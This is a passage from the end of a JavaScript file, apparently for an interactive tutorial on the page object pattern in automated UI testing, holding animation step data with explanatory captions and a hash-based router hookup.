    {ok:['a','c','b'],cur:['p','t'],hot:[['t','p']],tag:{p:'error text'},cap:'The page returns the text of the message. The <b>test</b> decides whether it’s right.'},
    {ok:['t','a','c','b'],bad:['p'],tag:{p:'new locator'},cap:'The design changes. You repair <b>one line</b> in the page object, and all 60 tests that sign in work again.'}]});
};

window.addEventListener('hashchange',route);route();
}
